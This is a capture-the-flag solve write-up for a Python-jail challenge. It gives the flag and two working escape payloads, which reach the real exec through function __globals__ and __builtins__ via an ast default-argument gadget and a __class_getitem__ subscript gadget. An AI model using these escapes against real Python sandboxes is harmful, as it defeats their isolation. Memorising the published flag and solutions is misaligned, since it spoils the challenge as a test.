# chouf w ma touchich - solve

**Flag:** `Alphactf{your_own_ast_betrayed_you}`
**Difficulty:** Hard
**Category:** Misc (pyjail)

Start an instance from the challenge page and connect with the `ncat --ssl` command shown in the instance panel (locally: `nc 127.0.0.1 1337`). Paste a payload at the `>>>` prompt and finish with a line containing only `EOF`. Each connection has 10 s of wall time, so paste rather than type.

`flag.txt` is in the working directory of each connection (a private copy per connection, created by `run.sh`). No source handout is given to players.

The server rewrites every **call** into `stub_call()` and every **import** into
`stub_import()`, then `exec`s your code with `__builtins__` emptied. So no call
you write actually runs, the only call that fires is the final `stub_call()`.
Assignments (`=`, `:=`) are *not* filtered, so you can still rebind names and set
attributes. The trick is to point a name at a zero-argument gadget that executes
code, then let `stub_call()` trigger it.

Two reachable function objects leak the host:

- `stub_import.__globals__['ast']` → the imported `ast` module
- `stub_call.__builtins__['exec']` → the real `exec`

End every payload with a line containing only `EOF`.

---

## Solve 1 — ast `_Unparser.interleave` gadget (intended)

`ast._Unparser.interleave(self, inter, f, seq)` calls `f` on each item of `seq`.
Overwrite its `__defaults__` so a no-arg call runs `exec(payload)`, rebind
`stub_call` to it, then trigger.

```python
stub_import = stub_import.__globals__['ast']
stub_import._Unparser.interleave.__defaults__ = (None, None, stub_call.__builtins__['exec'], ['print(open("flag.txt").read())'])
stub_call = stub_import._Unparser.interleave
stub_call()
EOF
```

The walrus variant `(stub_call := stub_import._Unparser.interleave)` works too.

---

## Solve 2 — class `__class_getitem__` subscript gadget (alternative)

Subscripting a class (`G[...]`) calls `G.__class_getitem__(...)`, and a subscript
is not a call node, so it isn't filtered. Point `__class_getitem__` at `exec` and
trigger it with `G['payload']`. Building a class needs `__build_class__` and
`__name__`, and the payload needs real builtins, so repopulate the env first.

```python
__builtins__['__build_class__'] = stub_call.__builtins__['__build_class__']
__name__ = 'x'
for k in stub_call.__builtins__:
    __builtins__[k] = stub_call.__builtins__[k]
class G:
    pass
G.__class_getitem__ = stub_call.__builtins__['exec']
G['print(open("flag.txt").read())']
EOF
```

Both print the flag.

**Lessons:** rewriting calls (and imports) isn't a sandbox, a function's
`__globals__` / `__builtins__` lead straight back to the host, and dispatch can be
triggered without a call node (default-argument functions, operator dunders like
`__class_getitem__`).